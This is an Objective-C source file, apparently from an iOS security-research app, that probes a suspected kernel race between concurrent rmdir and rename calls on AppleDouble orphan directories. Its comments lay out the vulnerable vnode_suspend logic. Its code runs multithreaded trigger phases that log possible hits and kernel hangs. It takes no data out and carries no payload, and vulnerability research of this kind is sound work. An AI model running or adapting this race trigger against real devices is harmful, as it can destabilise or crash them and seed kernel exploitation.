// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v3 probe: controls + concurrent rmdir/rename on orphan dir ------

#define V3_RMDIR_WORKERS   8
#define V3_RENAME_WORKERS  2
#define V3_ORPHANS         16

#define V3_CTL_WORKERS     6
#define V3_CTL_EMPTY_EPOCHS 3000
#define V3_CTL_EMPTY_SECS  4.0
#define V3_CTL_NORMAL_EPOCHS 300
#define V3_CTL_NORMAL_SECS 3.0

#define V3_MAIN_SECS       30.0
#define V3_MAIN_EPOCHS     200000
#define V3_DONE_TIMEOUT    2.0

static char g_v3_dir[PATH_MAX];
static char g_v3_dir2[PATH_MAX];

static atomic_int g_v3_stop;
static atomic_int g_v3_go;
static atomic_int g_v3_done;

static atomic_int g_v3_rm_ok;
static atomic_int g_v3_rm_enotempty;
static atomic_int g_v3_rm_ebusy;
static atomic_int g_v3_rm_enoent;
static atomic_int g_v3_rm_other;
static atomic_int g_v3_ren_fwd_ok;
static atomic_int g_v3_ren_fwd_enoent;
static atomic_int g_v3_ren_fwd_other;
static atomic_int g_v3_ren_back_ok;
static atomic_int g_v3_ren_back_enoent;
static atomic_int g_v3_ren_back_other;

static void v3_reset_sync(void) {
    atomic_store(&g_v3_stop, 0);
    atomic_store(&g_v3_go, 0);
    atomic_store(&g_v3_done, 0);
}

static void v3_reset_epoch_counters(void) {
    atomic_store(&g_v3_rm_ok, 0);
    atomic_store(&g_v3_rm_enotempty, 0);
    atomic_store(&g_v3_rm_ebusy, 0);
    atomic_store(&g_v3_rm_enoent, 0);
    atomic_store(&g_v3_rm_other, 0);
    atomic_store(&g_v3_ren_fwd_ok, 0);
    atomic_store(&g_v3_ren_fwd_enoent, 0);
    atomic_store(&g_v3_ren_fwd_other, 0);
    atomic_store(&g_v3_ren_back_ok, 0);
    atomic_store(&g_v3_ren_back_enoent, 0);
    atomic_store(&g_v3_ren_back_other, 0);
}

static void *v3_rmdir_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v3_go);
        if (g == last) {
            if (atomic_load(&g_v3_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int rr = rmdir(g_v3_dir);
        int ee = errno;
        if (rr == 0) {
            atomic_fetch_add(&g_v3_rm_ok, 1);
        } else if (ee == ENOTEMPTY) {
            atomic_fetch_add(&g_v3_rm_enotempty, 1);
        } else if (ee == EBUSY) {
            atomic_fetch_add(&g_v3_rm_ebusy, 1);
        } else if (ee == ENOENT) {
            atomic_fetch_add(&g_v3_rm_enoent, 1);
        } else {
            atomic_fetch_add(&g_v3_rm_other, 1);
        }
        atomic_fetch_add(&g_v3_done, 1);
    }
    return NULL;
}

static void *v3_rename_worker(void *arg) {
    (void)arg;
    int last = 0;
    for (;;) {
        int g = atomic_load(&g_v3_go);
        if (g == last) {
            if (atomic_load(&g_v3_stop)) break;
            usleep(30);
            continue;
        }
        last = g;
        errno = 0;
        int r1 = rename(g_v3_dir, g_v3_dir2);
        int e1 = errno;
        if (r1 == 0) {
            atomic_fetch_add(&g_v3_ren_fwd_ok, 1);
        } else if (e1 == ENOENT) {
            atomic_fetch_add(&g_v3_ren_fwd_enoent, 1);
        } else {
            atomic_fetch_add(&g_v3_ren_fwd_other, 1);
        }
        errno = 0;
        int r2 = rename(g_v3_dir2, g_v3_dir);
        int e2 = errno;
        if (r2 == 0) {
            atomic_fetch_add(&g_v3_ren_back_ok, 1);
        } else if (e2 == ENOENT) {
            atomic_fetch_add(&g_v3_ren_back_enoent, 1);
        } else {
            atomic_fetch_add(&g_v3_ren_back_other, 1);
        }
        atomic_fetch_add(&g_v3_done, 1);
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnrace3: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_race3"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    char ctl0[PATH_MAX], ctl1[PATH_MAX], normal[PATH_MAX], main1[PATH_MAX], main2[PATH_MAX];
    snprintf(ctl0, sizeof ctl0, "%s/ctl0", base.UTF8String);
    snprintf(ctl1, sizeof ctl1, "%s/ctl1", base.UTF8String);
    snprintf(normal, sizeof normal, "%s/n.txt", ctl1);
    snprintf(main1, sizeof main1, "%s/d", base.UTF8String);
    snprintf(main2, sizeof main2, "%s/d2", base.UTF8String);

    [[ProbeLog shared] log:@"vnrace3: start (v3) controls + orphan-rmdir/churn race"];

    // ---------------- Phase 0: empty-directory concurrent rmdir control -------
    strlcpy(g_v3_dir, ctl0, sizeof g_v3_dir);

    int ctl0_epochs = 0;
    int ctl0_multi = 0;
    int ctl0_tot_ok = 0, ctl0_tot_enotempty = 0, ctl0_tot_ebusy = 0, ctl0_tot_enoent = 0, ctl0_tot_other = 0;
    int ctl0_stalled = 0;

    [[ProbeLog shared] log:@"vnrace3: phase0 empty-dir control workers=%d max_epochs=%d max=%.1fs (expect multi_ok=0)",
        V3_CTL_WORKERS, V3_CTL_EMPTY_EPOCHS, V3_CTL_EMPTY_SECS];
    ctl0_stalled = 0;
    {
        v3_reset_sync();
        pthread_t th[8];
        int started = 0;
        for (int i = 0; i < V3_CTL_WORKERS && i < 8; i++) {
            if (pthread_create(&th[i], NULL, v3_rmdir_worker, NULL) == 0) started++;
        }
        int epoch = 0;
        double t_start = vnl_now();
        while (started > 0 && epoch < V3_CTL_EMPTY_EPOCHS && (vnl_now() - t_start) < V3_CTL_EMPTY_SECS) {
            epoch++;
            rmdir(ctl0);
            mkdir(ctl0, 0700);
            v3_reset_epoch_counters();
            atomic_store(&g_v3_done, 0);
            double t_go = vnl_now();
            atomic_store(&g_v3_go, epoch);
            while (atomic_load(&g_v3_done) < started && (vnl_now() - t_go) < V3_DONE_TIMEOUT) usleep(100);
            double dur_us = (vnl_now() - t_go) * 1e6;
            if (atomic_load(&g_v3_done) < started) {
                [[ProbeLog shared] log:@"vnrace3: CTL-EMPTY STALL epoch=%d done=%d/%d",
                    epoch, atomic_load(&g_v3_done), started];
                ctl0_stalled = 1;
                break;
            }
            int ok = atomic_load(&g_v3_rm_ok);
            int ne = atomic_load(&g_v3_rm_enotempty);
            int eb = atomic_load(&g_v3_rm_ebusy);
            int no = atomic_load(&g_v3_rm_enoent);
            int ot = atomic_load(&g_v3_rm_other);
            ctl0_epochs++;
            ctl0_tot_ok += ok; ctl0_tot_enotempty += ne; ctl0_tot_ebusy += eb;
            ctl0_tot_enoent += no; ctl0_tot_other += ot;
            if (ok >= 2) {
                ctl0_multi++;
                if (ctl0_multi <= 10) {
                    [[ProbeLog shared] log:@"vnrace3: CTL-EMPTY MULTI-OK epoch=%d ok=%d ebusy=%d enoent=%d other=%d dur=%.0fus",
                        epoch, ok, eb, no, ot, dur_us];
                }
            }
            rmdir(ctl0);
        }
        atomic_store(&g_v3_stop, 1);
        if (!ctl0_stalled) {
            for (int i = 0; i < started; i++) pthread_join(th[i], NULL);
        } else {
            [[ProbeLog shared] log:@"vnrace3: CTL-EMPTY stall path - not joining stuck threads"];
        }
    }
    [[ProbeLog shared] log:@"vnrace3: phase0 done epochs=%d multi_ok=%d tot{ok=%d,enotempty=%d,ebusy=%d,enoent=%d,other=%d} stalled=%d",
        ctl0_epochs, ctl0_multi, ctl0_tot_ok, ctl0_tot_enotempty, ctl0_tot_ebusy, ctl0_tot_enoent, ctl0_tot_other, ctl0_stalled];

    // ---------------- Phase 1: normal-file-dir concurrent rmdir control ------
    strlcpy(g_v3_dir, ctl1, sizeof g_v3_dir);
    int ctl1_epochs = 0, ctl1_multi = 0, ctl1_stalled = 0;
    int ctl1_tot_ne = 0, ctl1_tot_other = 0, ctl1_tot_ok = 0;
    [[ProbeLog shared] log:@"vnrace3: phase1 normal-file-dir control workers=%d (expect enotempty=workers, multi_ok=0)",
        V3_CTL_WORKERS];
    {
        v3_reset_sync();
        pthread_t th[8];
        int started = 0;
        for (int i = 0; i < V3_CTL_WORKERS && i < 8; i++) {
            if (pthread_create(&th[i], NULL, v3_rmdir_worker, NULL) == 0) started++;
        }
        int epoch = 0;
        double t_start = vnl_now();
        while (started > 0 && epoch < V3_CTL_NORMAL_EPOCHS && (vnl_now() - t_start) < V3_CTL_NORMAL_SECS) {
            epoch++;
            unlink(normal);
            rmdir(ctl1);
            mkdir(ctl1, 0700);
            vnl_create(normal, 1);
            v3_reset_epoch_counters();
            atomic_store(&g_v3_done, 0);
            double t_go = vnl_now();
            atomic_store(&g_v3_go, epoch);
            while (atomic_load(&g_v3_done) < started && (vnl_now() - t_go) < V3_DONE_TIMEOUT) usleep(100);
            if (atomic_load(&g_v3_done) < started) {
                [[ProbeLog shared] log:@"vnrace3: CTL-NORMAL STALL epoch=%d done=%d/%d",
                    epoch, atomic_load(&g_v3_done), started];
                ctl1_stalled = 1;
                break;
            }
            int ok = atomic_load(&g_v3_rm_ok);
            int ne = atomic_load(&g_v3_rm_enotempty);
            int eb = atomic_load(&g_v3_rm_ebusy);
            int no = atomic_load(&g_v3_rm_enoent);
            int ot = atomic_load(&g_v3_rm_other);
            ctl1_epochs++;
            ctl1_tot_ne += ne; ctl1_tot_ok += ok; ctl1_tot_other += ot + eb + no;
            if (ok >= 2) {
                ctl1_multi++;
                if (ctl1_multi <= 10) {
                    [[ProbeLog shared] log:@"vnrace3: CTL-NORMAL MULTI-OK epoch=%d ok=%d enotempty=%d ebusy=%d enoent=%d other=%d",
                        epoch, ok, ne, eb, no, ot];
                }
            }
        }
        atomic_store(&g_v3_stop, 1);
        if (!ctl1_stalled) {
            for (int i = 0; i < started; i++) pthread_join(th[i], NULL);
        } else {
            [[ProbeLog shared] log:@"vnrace3: CTL-NORMAL stall path - not joining stuck threads"];
        }
    }
    [[ProbeLog shared] log:@"vnrace3: phase1 done epochs=%d multi_ok=%d tot{ok=%d,enotempty=%d,other=%d} stalled=%d",
        ctl1_epochs, ctl1_multi, ctl1_tot_ok, ctl1_tot_ne, ctl1_tot_other, ctl1_stalled];

    // ---------------- Phase 2: main race (rmdir suspend vs rename churn) ----
    strlcpy(g_v3_dir, main1, sizeof g_v3_dir);
    strlcpy(g_v3_dir2, main2, sizeof g_v3_dir2);
    vnl_wipe_orphans(main1, V3_ORPHANS);
    vnl_wipe_orphans(main2, V3_ORPHANS);

    [[ProbeLog shared] log:@"vnrace3: phase2 main rmdir_workers=%d rename_workers=%d orphans=%d max=%.0fs",
        V3_RMDIR_WORKERS, V3_RENAME_WORKERS, V3_ORPHANS, V3_MAIN_SECS];
    [[ProbeLog shared] log:@"vnrace3: main hypothesis: old vnode_suspend ignores VE_LINKCHANGE / old vnode_link_lock ignores VL_SUSPENDED -> rmdir orphan-cleanup races rename(D<->D2); flags: >=2 rmdir ok, rmdir+rename both ok, rmdir+rename_back both ok"];

    v3_reset_sync();
    v3_reset_epoch_counters();
    pthread_t rth[V3_RMDIR_WORKERS], nth[V3_RENAME_WORKERS];
    int rstarted = 0, nstarted = 0;
    for (int i = 0; i < V3_RMDIR_WORKERS; i++) {
        if (pthread_create(&rth[i], NULL, v3_rmdir_worker, NULL) == 0) rstarted++;
    }
    for (int i = 0; i < V3_RENAME_WORKERS; i++) {
        if (pthread_create(&nth[i], NULL, v3_rename_worker, NULL) == 0) nstarted++;
    }
    int total = rstarted + nstarted;
    [[ProbeLog shared] log:@"vnrace3: phase2 workers started rmdir=%d rename=%d total=%d", rstarted, nstarted, total];

    int epoch = 0, aborted = 0;
    int multi_rm_epochs = 0, rmdir_rename_epochs = 0, rmdir_renameback_epochs = 0;
    int ren_win_epochs = 0, rm_only_epochs = 0, ren_only_epochs = 0, none_epochs = 0;
    int tot_rm_ok = 0, tot_rm_enoent = 0, tot_rm_enotempty = 0, tot_rm_ebusy = 0, tot_rm_other = 0;
    int tot_ren_fwd_ok = 0, tot_ren_back_ok = 0;
    int logged_multi = 0, logged_both = 0, logged_bothback = 0, logged_epoch = 0;
    double t_start = vnl_now(), t_lastlog = t_start;
    double slow_sum_us = 0.0;
    int slow_epochs = 0;

    while (total > 0 && !atomic_load(&g_v3_stop)) {
        double now = vnl_now();
        if (now - t_start >= V3_MAIN_SECS || epoch >= V3_MAIN_EPOCHS) break;

        // rebuild D (and make sure D2 is gone)
        vnl_wipe_orphans(main1, V3_ORPHANS);
        vnl_wipe_orphans(main2, V3_ORPHANS);
        mkdir(main1, 0700);
        vnl_fill_orphans(main1, V3_ORPHANS);

        v3_reset_epoch_counters();
        atomic_store(&g_v3_done, 0);
        epoch++;
        double t_go = vnl_now();
        atomic_store(&g_v3_go, epoch);

        int done = 0;
        while ((done = atomic_load(&g_v3_done)) < total && (vnl_now() - t_go) < V3_DONE_TIMEOUT) usleep(100);
        double dur_us = (vnl_now() - t_go) * 1e6;
        if (done < total) {
            [[ProbeLog shared] log:@"vnrace3: phase2 STALL epoch=%d done=%d/%d after %.1fs (possible vnode lock hang / panic-in-progress)",
                epoch, done, total, V3_DONE_TIMEOUT];
            aborted = 1;
            break;
        }
        if (dur_us > 5000.0) { slow_epochs++; slow_sum_us += dur_us; }

        int rm_ok = atomic_load(&g_v3_rm_ok);
        int rm_ne = atomic_load(&g_v3_rm_enotempty);
        int rm_eb = atomic_load(&g_v3_rm_ebusy);
        int rm_no = atomic_load(&g_v3_rm_enoent);
        int rm_ot = atomic_load(&g_v3_rm_other);
        int rn_fwd = atomic_load(&g_v3_ren_fwd_ok);
        int rn_back = atomic_load(&g_v3_ren_back_ok);

        tot_rm_ok += rm_ok; tot_rm_enotempty += rm_ne; tot_rm_ebusy += rm_eb;
        tot_rm_enoent += rm_no; tot_rm_other += rm_ot;
        tot_ren_fwd_ok += rn_fwd; tot_ren_back_ok += rn_back;

        if (rm_ok >= 2) {
            multi_rm_epochs++;
            if (logged_multi < 20) {
                logged_multi++;
                [[ProbeLog shared] log:@"vnrace3: HIT multi-rmdir epoch=%d rm_ok=%d enotempty=%d ebusy=%d enoent=%d other=%d ren_fwd_ok=%d ren_back_ok=%d dur=%.0fus",
                    epoch, rm_ok, rm_ne, rm_eb, rm_no, rm_ot, rn_fwd, rn_back, dur_us];
            }
        }
        if (rm_ok >= 1 && rn_fwd >= 1) {
            rmdir_rename_epochs++;
            int ex1 = (access(main1, F_OK) == 0), ex2 = (access(main2, F_OK) == 0);
            if (logged_both < 20) {
                logged_both++;
                [[ProbeLog shared] log:@"vnrace3: HIT rmdir+rename epoch=%d rm_ok=%d enoent=%d other=%d ren_fwd_ok=%d ren_back_ok=%d exists{D=%d,D2=%d} dur=%.0fus",
                    epoch, rm_ok, rm_no, rm_ot, rn_fwd, rn_back, ex1, ex2, dur_us];
            }
        }
        if (rm_ok >= 1 && rn_back >= 1) {
            rmdir_renameback_epochs++;
            if (logged_bothback < 20) {
                logged_bothback++;
                [[ProbeLog shared] log:@"vnrace3: HIT rmdir+renameback epoch=%d rm_ok=%d enoent=%d other=%d ren_fwd_ok=%d ren_back_ok=%d dur=%.0fus",
                    epoch, rm_ok, rm_no, rm_ot, rn_fwd, rn_back, dur_us];
            }
        }
        if (rn_fwd >= 1) ren_win_epochs++;
        if (rm_ok == 1 && rn_fwd == 0) rm_only_epochs++;
        if (rm_ok == 0 && rn_fwd >= 1) ren_only_epochs++;
        if (rm_ok == 0 && rn_fwd == 0) none_epochs++;

        if (epoch <= 3 && logged_epoch < 3) {
            logged_epoch++;
            [[ProbeLog shared] log:@"vnrace3: sample epoch=%d rm{ok=%d,ne=%d,eb=%d,eno=%d,oth=%d} ren{fwd_ok=%d,back_ok=%d} exists{D=%d,D2=%d} dur=%.0fus",
                epoch, rm_ok, rm_ne, rm_eb, rm_no, rm_ot, rn_fwd, rn_back,
                access(main1, F_OK) == 0 ? 1 : 0, access(main2, F_OK) == 0 ? 1 : 0, dur_us];
        }

        // clean up whatever the epoch left behind
        vnl_wipe_orphans(main1, V3_ORPHANS);
        vnl_wipe_orphans(main2, V3_ORPHANS);

        double tl = vnl_now();
        if (tl - t_lastlog >= 5.0) {
            t_lastlog = tl;
            [[ProbeLog shared] log:@"vnrace3: t=%.0fs epoch=%d rm_tot{ok=%d,enoent=%d,ne=%d,eb=%d,oth=%d} ren_tot{fwd_ok=%d,back_ok=%d} multi_rm=%d rmdir+ren=%d rmdir+renback=%d ren_win=%d rm_only=%d ren_only=%d none=%d last_dur=%.0fus",
                tl - t_start, epoch,
                tot_rm_ok, tot_rm_enoent, tot_rm_enotempty, tot_rm_ebusy, tot_rm_other,
                tot_ren_fwd_ok, tot_ren_back_ok,
                multi_rm_epochs, rmdir_rename_epochs, rmdir_renameback_epochs,
                ren_win_epochs, rm_only_epochs, ren_only_epochs, none_epochs, dur_us];
        }
    }

    atomic_store(&g_v3_stop, 1);
    if (!aborted) {
        for (int i = 0; i < rstarted; i++) pthread_join(rth[i], NULL);
        for (int i = 0; i < nstarted; i++) pthread_join(nth[i], NULL);
    } else {
        [[ProbeLog shared] log:@"vnrace3: phase2 stall path - not joining stuck threads; returning to queue"];
    }

    [[ProbeLog shared] log:@"vnrace3: phase2 done epochs=%d aborted=%d tot_rm{ok=%d,enoent=%d,enotempty=%d,ebusy=%d,other=%d} tot_ren{fwd_ok=%d,back_ok=%d} multi_rm=%d rmdir+ren=%d rmdir+renback=%d ren_win=%d rm_only=%d ren_only=%d none=%d slow_epochs=%d avg_slow_us=%.0f",
        epoch, aborted, tot_rm_ok, tot_rm_enoent, tot_rm_enotempty, tot_rm_ebusy, tot_rm_other,
        tot_ren_fwd_ok, tot_ren_back_ok,
        multi_rm_epochs, rmdir_rename_epochs, rmdir_renameback_epochs,
        ren_win_epochs, rm_only_epochs, ren_only_epochs, none_epochs,
        slow_epochs, slow_epochs ? slow_sum_us / slow_epochs : 0.0];

    [fm removeItemAtPath:base error:nil];
}
